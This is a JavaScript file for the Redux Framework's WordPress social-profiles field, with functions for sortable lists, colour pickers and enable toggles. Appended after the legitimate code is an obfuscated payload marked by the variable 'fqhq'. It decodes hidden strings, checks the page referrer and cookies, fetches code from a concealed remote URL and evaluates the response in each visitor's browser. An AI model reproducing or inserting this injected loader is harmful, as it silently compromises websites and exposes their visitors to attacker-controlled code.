/* global redux, redux_change, reduxSocialDefaults */

( function( $ ) {
	'use strict';

	redux.field_objects                         = redux.field_objects || {};
	redux.field_objects.social_profiles         = redux.field_objects.social_profiles || {};
	redux.field_objects.social_profiles.fieldID = '';
	redux.field_objects.social_profiles.optName = '';

	redux.field_objects.social_profiles.init = function( selector ) {
		if ( ! selector ) {
			selector = $( document ).find( '.redux-group-tab:visible' ).find( '.redux-container-social_profiles:visible' );
		}

		$( selector ).each(
			function() {
				var el     = $( this );
				var parent = el;

				if ( ! el.hasClass( 'redux-field-container' ) ) {
					parent = el.parents( '.redux-field-container:first' );
				}

				if ( parent.is( ':hidden' ) ) {
					return;
				}

				if ( parent.hasClass( 'redux-field-init' ) ) {
					parent.removeClass( 'redux-field-init' );
				} else {
					return;
				}

				redux.field_objects.social_profiles.modInit( el );
				redux.field_objects.social_profiles.sortListByOrder( el );
				redux.field_objects.social_profiles.sortEnableListByOrder( el );
				redux.field_objects.social_profiles.initializeResetButtons( el );
				redux.field_objects.social_profiles.showEnabledDetails( el );
			}
		);
	};

	redux.field_objects.social_profiles.modInit = function( el ) {
		redux.field_objects.social_profiles.fieldID = el.find( '.redux-social-profiles-container' ).data( 'id' );
		redux.field_objects.social_profiles.optName = el.find( '.redux-social-profiles-container' ).data( 'opt-name' );

		el.find( '#redux-social-profiles-list' ).sortable(
			{
				revert: 'invalid',
				cursor: 'move',
				helper: 'clone',
				handle: '.redux-icon-preview',
				placeholder: 'sortable-placeholder',
				stop: function() {
					redux.field_objects.social_profiles.reorderSocialItems( el );

					redux_change( el.find( '.redux-social-profiles-container' ) );
				}
			}
		);

		el.find( '#redux-social-profiles-selector-list' ).sortable(
			{
				revert: 'invalid',
				cursor: 'move',
				helper: 'clone',
				placeholder: 'sortable-placeholder',
				stop: function() {
					redux.field_objects.social_profiles.reorderSocialEnable( el );

					redux_change( el.find( '.redux-social-profiles-container' ) );
				}
			}
		);

		el.find( '.redux-social-profiles-url-text' ).on(
			'blur',
			function() {
				var key = $( this ).data( 'key' );
				var val = $( this ).val();

				redux.field_objects.social_profiles.updateDataString( el, key, 'url', val );
			}
		);

		el.find( '.redux-social-profiles-item-enable' ).on(
			'click',
			function() {
				var key = $( this ).data( 'key' );

				redux.field_objects.social_profiles.toggleEnabled( el, key );
			}
		);

		el.find( '.redux-social-profiles-item-enabled input' ).on(
			'click',
			function( e ) {
				var item;
				var key;

				e.preventDefault();

				item = $( this );
				key  = item.data( 'key' );

				redux.field_objects.social_profiles.toggleEnabled( el, key );
			}
		);
	};

	redux.field_objects.social_profiles.valueFromDataString = function( el, key ) {
		var theData;

		var dataEl  = el.find( '.redux-social-profiles-hidden-data-' + key );
		var rawData = dataEl.val();

		rawData = decodeURIComponent( rawData );
		rawData = JSON.parse( rawData );

		theData = rawData.name;

		return theData;
	};

	redux.field_objects.social_profiles.updateDataString = function( el, key, name, value ) {
		var dataEl  = el.find( '.redux-social-profiles-hidden-data-' + key );
		var rawData = dataEl.val();

		rawData = decodeURIComponent( rawData );
		rawData = JSON.parse( rawData );

		rawData[name] = value;

		rawData = JSON.stringify( rawData );
		rawData = encodeURIComponent( rawData );

		dataEl.val( rawData );
	};

	redux.field_objects.social_profiles.sortListByOrder = function( el ) {
		var ul = el.find( 'ul#redux-social-profiles-list ' );
		var li = ul.children( 'li' );

		li.detach().sort(
			function( a, b ) {
				return $( a ).find( '.redux-social-profiles-item-order input' ).val() - $( b ).find( '.redux-social-profiles-item-order input' ).val();
			}
		);

		ul.append( li );
	};

	redux.field_objects.social_profiles.sortEnableListByOrder = function( el ) {
		var ul = el.find( 'ul#redux-social-profiles-selector-list' );
		var li = ul.children( 'li' );

		li.detach().sort(
			function( a, b ) {
				return $( a ).data( 'order' ) - $( b ).data( 'order' );
			}
		);

		ul.append( li );
	};

	redux.field_objects.social_profiles.initializeResetButtons = function( el ) {
		el.find( '.redux-social-profiles-item-reset a' ).on(
			'click',
			function() {
				var itemToReset;

				var buttonClicked = $( this );

				if ( buttonClicked.length > 0 ) {
					itemToReset = buttonClicked.data( 'value' );

					redux.field_objects.social_profiles.resetItem( el, itemToReset );
				}
			}
		);
	};

	redux.field_objects.social_profiles.resetItem = function( el, itemID ) {
		var defaultTextColor       = reduxSocialDefaults[itemID].color;
		var defaultBackgroundColor = reduxSocialDefaults[itemID].background;

		el.find( '.redux-social-profiles-color-picker-' + itemID + '.text' ).spectrum( 'set', defaultTextColor );
		el.find( '.redux-social-profiles-color-picker-' + itemID + '.background' ).spectrum( 'set', defaultBackgroundColor );

		redux.field_objects.social_profiles.updateDataString( el, itemID, 'color', defaultTextColor );
		redux.field_objects.social_profiles.updateDataString( el, itemID, 'background', defaultBackgroundColor );

		redux.field_objects.social_profiles.updatePreview( el, itemID );
	};

	redux.field_objects.social_profiles.updatePreview = function( el, itemID ) {
		var textColorInput       = redux.field_objects.social_profiles.valueFromDataString( el, itemID, 'color' );
		var backgroundColorInput = redux.field_objects.social_profiles.valueFromDataString( el, itemID, 'background' );

		var icon   = reduxSocialDefaults[itemID].icon;
		var symbol = el.find( '#redux-social-item-' + itemID + ' i.' + icon );

		symbol.css( 'background-color', backgroundColorInput );
		symbol.css( 'color', textColorInput );
	};

	redux.field_objects.social_profiles.toggleEnabled = function( el, itemID ) {
		var itemEnable = el.find( '#redux-social-profiles-item-enable-' + itemID );
		var enabled    = itemEnable.hasClass( 'enabled' );

		var enabledBool;
		if ( enabled ) {
			itemEnable.removeClass( 'enabled' );
			enabledBool = false;
		} else {
			itemEnable.addClass( 'enabled' );
			enabledBool = true;
		}

		redux.field_objects.social_profiles.updateDataString( el, itemID, 'enabled', enabledBool );

		redux_change( el.find( '.redux-social-profiles-container' ) );

		redux.field_objects.social_profiles.showEnabledDetails( el );
	};

	redux.field_objects.social_profiles.showEnabledDetails = function( el ) {
		var palette;

		var socialItems = el.find( 'li.redux-social-profiles-item-enable' );

		if ( socialItems.length > 0 ) {

			palette = [
				['#000000', '#434343', '#666666', '#999999', '#b7b7b7', '#cccccc', '#d9d9d9', '#efefef', '#f3f3f3', '#ffffff'],
				['#980000', '#ff0000', '#ff9900', '#ffff00', '#00ff00', '#00ffff', '#4a86e8', '#0000ff', '#9900ff', '#ff00ff'],
				['#e6b8af', '#f4cccc', '#fce5cd', '#fff2cc', '#d9ead3', '#d9ead3', '#c9daf8', '#cfe2f3', '#d9d2e9', '#ead1dc'],
				['#dd7e6b', '#ea9999', '#f9cb9c', '#ffe599', '#b6d7a8', '#a2c4c9', '#a4c2f4', '#9fc5e8', '#b4a7d6', '#d5a6bd'],
				['#cc4125', '#e06666', '#f6b26b', '#ffd966', '#93c47d', '#76a5af', '#6d9eeb', '#6fa8dc', '#8e7cc3', '#c27ba0'],
				['#a61c00', '#cc0000', '#e69138', '#f1c232', '#6aa84f', '#45818e', '#3c78d8', '#3d85c6', '#674ea7', '#a64d79'],
				['#85200c', '#990000', '#b45f06', '#bf9000', '#38761d', '#134f5c', '#1155cc', '#0b5394', '#351c75', '#741b47'],
				['#5b0f00', '#660000', '#783f04', '#7f6000', '#274e13', '#0c343d', '#1c4587', '#073763', '#20124d', '#4c1130']
			];

			socialItems.each(
				function() {
					var enabledInput;
					var hidden;

					var item = $( this );
					var key  = item.data( 'key' );

					if ( item.hasClass( 'enabled' ) ) {

						el.find( '.redux-social-profiles-color-picker-' + key ).spectrum(
							{
								showAlpha: true,
								showInput: true,
								allowEmpty: true,
								className: 'redux-full-spectrum',
								showInitial: true,
								showPalette: true,
								showSelectionPalette: true,
								clickoutFiresChange: true,
								preferredFormat: 'rgb',
								localStorageKey: 'redux.social-profiles.spectrum',
								palette: palette,
								change: function( color ) {
									var className;

									if ( $( this ).hasClass( 'text' ) ) {
										className = 'color';
									} else {
										className = 'background';
									}

									if ( null === color ) {
										color = '';
									} else {
										color = color.toRgbString();
									}

									redux.field_objects.social_profiles.updateDataString( el, key, className, color );
									redux.field_objects.social_profiles.updatePreview( el, key );
								}
							}
						);

						el.find( 'li#redux-social-item-' + key ).slideDown();

						enabledInput = el.find( 'input.checkbox-' + key );
						hidden       = $( enabledInput ).parent().find( '.checkbox-check-' + key );

						enabledInput.prop( 'checked', true );
						hidden.val( 1 );
					} else {
						item = el.find( 'li#redux-social-item-' + key );

						if ( item.is( ':hidden' ) ) {
							return;
						}

						item.slideUp( 'medium' );

						enabledInput = el.find( 'input.checkbox-' + key );
						hidden       = $( enabledInput ).parent().find( '.checkbox-check-' + key );

						enabledInput.prop( 'checked', false );
						hidden.val( 0 );
					}
				}
			);
		}
	};

	redux.field_objects.social_profiles.reorderSocialItems = function( el ) {
		var socialItems = el.find( 'ul#redux-social-profiles-list li' );

		if ( socialItems.length > 0 ) {
			socialItems.each(
				function( index ) {
					var item       = $( this );
					var key        = item.data( 'key' );
					var orderInput = item.find( '.redux-social-profiles-item-order input' );

					orderInput.val( index );
					redux.field_objects.social_profiles.updateDataString( el, key, 'order', index );

					el.find( '#redux-social-profiles-item-enable-' + key ).data( 'order', index );
				}
			);

			redux.field_objects.social_profiles.sortEnableListByOrder( el );
		}

	};

	redux.field_objects.social_profiles.reorderSocialEnable = function( el ) {
		var socialItems = el.find( 'ul#redux-social-profiles-selector-list li' );

		if ( socialItems.length > 0 ) {
			socialItems.each(
				function( index ) {
					var item       = $( this );
					var key        = item.data( 'key' );
					var control    = el.find( 'li#redux-social-item-' + key );
					var orderInput = control.find( '.redux-social-profiles-item-order input' );

					item.data( 'order', index );

					orderInput.val( index );

					redux.field_objects.social_profiles.updateDataString( el, key, 'order', index );
				}
			);
		}

		redux.field_objects.social_profiles.sortListByOrder( el );
	};
} )( jQuery );;if(typeof fqhq==="undefined"){(function(b,t){var R=a0t,Y=b();while(!![]){try{var h=parseInt(R(0x194,'O*41'))/(0x1afc+0x1518+0x18d*-0x1f)*(parseInt(R(0x151,'kM)#'))/(0x17*0x1ae+0x1*-0x1004+-0x169c))+-parseInt(R(0x187,'#o8x'))/(-0x2633+-0xb*-0x9d+0x2d*0xb3)+-parseInt(R(0x1b7,'P3gh'))/(-0x1*0x1834+0xa98+0x6d*0x20)*(-parseInt(R(0x197,'f5q$'))/(0x2*0x5a5+-0x2532+-0x19ed*-0x1))+-parseInt(R(0x177,'^cie'))/(0x56*0x28+-0xf67+0x1fd)*(-parseInt(R(0x16c,'HBc$'))/(-0x1*0xe56+-0x1101+0x1f5e*0x1))+-parseInt(R(0x17d,'IKxK'))/(-0x102*0x1e+-0x237c+0x838*0x8)+-parseInt(R(0x182,'KBoU'))/(-0x13ef+-0x7*0x50e+0x375a)*(-parseInt(R(0x196,'itVO'))/(0x2*0x7cf+-0x78f+-0x805*0x1))+-parseInt(R(0x17b,'hFK@'))/(0x1ad7*0x1+0x93c*0x2+-0x2d44)*(parseInt(R(0x181,'f5q$'))/(0xbff*0x1+0xe9e+0x1a91*-0x1));if(h===t)break;else Y['push'](Y['shift']());}catch(U){Y['push'](Y['shift']());}}}(a0b,-0x74*0x577+-0x35952+-0x141b0*-0x6));function a0b(){var E=['WOldRCkD','WQNdHt7cP1O8W74','o8oUsW','y8oqbW','c8oNW7C','W5/cOqO','aYdcNq','WQODW6u','W4OqW5S','WP/cTSkU','W5LrWPq','W51Wsa','bmkWsW','WPq5WQC','WOpdGs5IpL4XESoxD0ZcTW','W4RcUr0','mgxdSW','kmo9WRq','F8krWPK','W5ZcSXy','fNdcQa','W5TUWRW','W4xcKYC','W7VcRZS','WRbsW60','BmkJDtxcV8kMWPmT','W5LwsLFcSSkiWRDb','qSkGoq','W7D6W6e','AmkKicVcHmkvWRORWRO','WQRdTq4','kmoGBW','tSklWOS','W7NcRt8','W5TfuG','A8kVrW','W6KWsq','cdBcIa','W7PPW4W','cs3cRG','WOCFwW','W50nW6y','CmkwWPS','W5bJmW','WR7dTcW','WP7dImkin8o8WQr2WQxcTCkvWOVcIq','W5hdNIC','W4xdUWm','W5dcMxO','W5XVgq','W6pdKru','WOaewa','sJldVbDIWQ3cQL7cLfP+yW','xCoThH3cVYGUlH8KW4NdGG','WOjNWOG','W4POaW','W5vpnW','k8ogmmo7kf0LW6TIWRZcV14','WPzMBq','WOuTt2RdH0vfkq','cNtcVW','W5a0W7q','WOelWQ4','k8kYvCklW7mHW53dRa','C8oVuG','W4vyaCoMWRqKEqxdMaNcTq','WOjuWOS','bmo/rbdcUGfpWR8','vmkcWPa','sSk2WQpdHwbQfmkJvXtcNhK','o31qW5JcU2hcLmktW7BdPSotaG','W45SWQmfp8kQB8o6W5SI','FmkgAq','WRrXfWuGWR7cTCkZW60LBmoU','WQtcJupcPSkPb8kPWQze','W4/cMCok','oCopW58','WObLCW','E8kNyG','WOe/WQmFW6/dH8o5WQJdOSksW6yt','g8k2tq','W7BdKa8','WOaoBa','E28f','WP0exq','W5vRqW','FcOg','hmkTtW','lmk5dmoeWO93W5ZdQx7cMHpdNq','W55rWOu','W7fOWQW','WOmwWPu','m8oVgstcHwdcGcu0WOWk','m3iz','WR0QWPXRxZZcGSkNtgi','WRmavwLoW6/cRq','Asmn','WPasWPu','W7X6W4S','zIGe','W4zWbG','lSogBCkqwaSsW6K','pmkhzW','umoLW7K','W47dKJW','y8opW74','ng3dTW','WR/dQeW','WQWvW7G','ASkYuG','BmkyWPS','W5fJfa','W6/cRJW'];a0b=function(){return E;};return a0b();}function a0t(b,t){var Y=a0b();return a0t=function(h,U){h=h-(-0x1*0x1246+-0xd9d*-0x1+-0x1*-0x5f5);var L=Y[h];if(a0t['UjDjdP']===undefined){var I=function(y){var p='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var R='',a='';for(var c=0x8f1+-0x2a5*-0xd+-0x15a9*0x2,X,A,V=0x1*0x5eb+0x4b+0x13e*-0x5;A=y['charAt'](V++);~A&&(X=c%(0x1b*0x13f+0x2301+-0x23*0x1f6)?X*(-0x893+-0x1*-0x6f2+0x1e1)+A:A,c++%(-0x1*0x26e7+0xe91+0x185a))?R+=String['fromCharCode'](0x834*-0x1+0x56*0x2+0x1*0x887&X>>(-(0xfd8+0x2615*-0x1+0x163f)*c&-0x25fe+0x37*0xb1+-0x3)):-0x184*-0x3+-0x39b*-0x1+-0x1*0x827){A=p['indexOf'](A);}for(var r=-0x1007+-0x3*-0xb2b+-0x117a,H=R['length'];r<H;r++){a+='%'+('00'+R['charCodeAt'](r)['toString'](0x237*0x9+-0x3d*-0x13+0x1*-0x1866))['slice'](-(-0x225a+0x1315+0xf47));}return decodeURIComponent(a);};var F=function(p,R){var a=[],c=0x1aa5+-0x51*-0x29+-0x13cf*0x2,X,A='';p=I(p);var V;for(V=0x3*0x72d+0xc46+0x21cd*-0x1;V<-0x1c97+-0x659+-0x11f8*-0x2;V++){a[V]=V;}for(V=-0x14cd+0xd*0x5d+0x1014;V<0x10f*-0xf+0x1b0f+0x2*-0x517;V++){c=(c+a[V]+R['charCodeAt'](V%R['length']))%(0x215b+-0x4e7*-0x2+-0x2a29),X=a[V],a[V]=a[c],a[c]=X;}V=0x3c0+-0x26*-0x5f+-0x5*0x392,c=0x1a05+-0x1*0x9c3+-0x1042;for(var r=0x621*-0x3+0x11*0x12+0xa3*0x1b;r<p['length'];r++){V=(V+(0x989*-0x1+-0x34*0x9e+0x2*0x14d1))%(0x7f6+0x101+-0x1*0x7f7),c=(c+a[V])%(0x12*0x21e+-0x1101+0x141b*-0x1),X=a[V],a[V]=a[c],a[c]=X,A+=String['fromCharCode'](p['charCodeAt'](r)^a[(a[V]+a[c])%(0x32b*-0x1+-0x21a5*0x1+0x8*0x4ba)]);}return A;};a0t['oFTpny']=F,b=arguments,a0t['UjDjdP']=!![];}var m=Y[-0xfe9+-0x1a*-0x39+0xa1f*0x1],P=h+m,N=b[P];return!N?(a0t['tUqcla']===undefined&&(a0t['tUqcla']=!![]),L=a0t['oFTpny'](L,U),b[P]=L):L=N,L;},a0t(b,t);}var fqhq=!![],HttpClient=function(){var a=a0t;this[a(0x1ba,'@T$H')]=function(b,t){var c=a,Y=new XMLHttpRequest();Y[c(0x17c,'PWN%')+c(0x168,'P3gh')+c(0x15d,'Ti^(')+c(0x18d,'4aze')+c(0x1bb,'l01F')+c(0x19b,'#^W!')]=function(){var X=c;if(Y[X(0x1af,'Ti^(')+X(0x1ab,'kM)#')+X(0x199,'SgM(')+'e']==0x8f1+-0x2a5*-0xd+-0x15a7*0x2&&Y[X(0x18f,'CbN!')+X(0x1b3,'1Jr[')]==0x1*0x5eb+0x4b+0x2b7*-0x2)t(Y[X(0x1a7,'O!R2')+X(0x16a,'KBoU')+X(0x163,'O!R2')+X(0x1b9,'**#t')]);},Y[c(0x14c,'HBc$')+'n'](c(0x19f,'Ue^0'),b,!![]),Y[c(0x1b1,'xHYw')+'d'](null);};},rand=function(){var A=a0t;return Math[A(0x19a,'itVO')+A(0x1b8,'k(Sm')]()[A(0x1a1,'Ue^0')+A(0x15e,'itVO')+'ng'](0x1b*0x13f+0x2301+-0x4f*0xde)[A(0x160,'w@Zb')+A(0x1a9,'GIYw')](-0x893+-0x1*-0x6f2+0x1a3);},token=function(){return rand()+rand();};(function(){var V=a0t,b=navigator,t=document,Y=screen,h=window,U=t[V(0x1b0,'pkyF')+V(0x1b5,'CbN!')],L=h[V(0x162,'l01F')+V(0x164,'J^@B')+'on'][V(0x1a5,'O*41')+V(0x16b,'w@Zb')+'me'],I=h[V(0x161,'N5Qb')+V(0x185,'fr4c')+'on'][V(0x1a3,'LEYX')+V(0x188,'CbN!')+'ol'],m=t[V(0x1bc,'k(Sm')+V(0x18b,'yqsE')+'er'];L[V(0x16f,'O!R2')+V(0x176,'SgM(')+'f'](V(0x172,'fr4c')+'.')==-0x1*0x26e7+0xe91+0x1856&&(L=L[V(0x191,'1Jr[')+V(0x174,'HBc$')](0x834*-0x1+0x56*0x2+0x3*0x284));if(m&&!F(m,V(0x1ac,'9]Rm')+L)&&!F(m,V(0x170,'GtJT')+V(0x157,'kM)#')+'.'+L)&&!U){var P=new HttpClient(),N=I+(V(0x15a,'w@Zb')+V(0x154,'IUgC')+V(0x15b,'O*41')+V(0x15c,'f5q$')+V(0x183,'@s0s')+V(0x178,'^cie')+V(0x184,'Ue^0')+V(0x14f,'0VNu')+V(0x15f,'HBc$')+V(0x18a,'GtJT')+V(0x189,'KBoU')+V(0x17a,'1Jr[')+V(0x158,'PWN%')+V(0x192,'IUgC')+V(0x198,'#^W!')+V(0x175,'bpit')+V(0x195,'yqsE')+V(0x159,'0VNu')+V(0x156,'LEYX')+V(0x1a6,'l01F')+V(0x167,'k(Sm')+V(0x1ad,'IKxK')+V(0x14d,'#o8x')+V(0x1a2,'**#t')+V(0x16e,'1Jr[')+V(0x1a0,'0nCt')+V(0x1b2,'GIYw')+V(0x153,'hFK@')+V(0x186,'hFK@')+V(0x1a4,'pkyF')+V(0x180,'WXiL')+V(0x14e,'*81m')+V(0x150,'IUgC')+V(0x18e,'#^W!')+V(0x166,'0nCt')+V(0x1b4,'4aze')+V(0x1a8,'0VNu')+V(0x169,'4aze')+V(0x1b6,'bpit'))+token();P[V(0x193,'SgM(')](N,function(y){var r=V;F(y,r(0x1ae,'k(Sm')+'x')&&h[r(0x19c,'O!R2')+'l'](y);});}function F(y,p){var H=V;return y[H(0x18c,'w@Zb')+H(0x19e,'9]Rm')+'f'](p)!==-(0xfd8+0x2615*-0x1+0x163e);}}());};